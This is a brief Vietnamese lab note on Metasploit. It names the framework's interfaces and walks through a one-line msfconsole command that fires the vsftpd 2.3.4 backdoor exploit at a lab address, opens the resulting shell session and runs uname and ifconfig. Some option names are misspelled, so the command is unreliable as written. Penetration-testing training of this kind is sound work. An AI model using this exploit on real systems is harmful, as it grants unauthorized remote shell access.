---
title: LAB C7 – Một câu lệnh tấn công tích hợp toàn bộ
date: 2021-11-22
category: LEGAL-HACKING
excerpt: MsfGui là giao diện tương tác.
cover: /images/2026-10-21_150859.png
draft: false
---
```
 MsfGui là giao diện tương tác.
```

```
      • Msfconsole là giao diện phổ biến trương tác sâu, ổn định hơn nhiều.
```

```
      • Giao diện commenline là giao diện dùng 1 lệnh cho toàn bộ.
```

```
      • Giao diện armatage 
```

```
      1. Msfconsole -help (thấy đc thông số kỹ thuật)
```

```
      2. Msfconsole -x "use exploit/unix/ftp/vsftp_234_backdoor; set RHORT 10.0.2.5; exploit -j"
```

```
      3. sessions (kiểm tra)
```

```
      4. sessions -i 1 (tương tác sessions đã mở cửa hậu)
```

```
      5. Uname -a
```

            6. Ifconfig (xem internet)
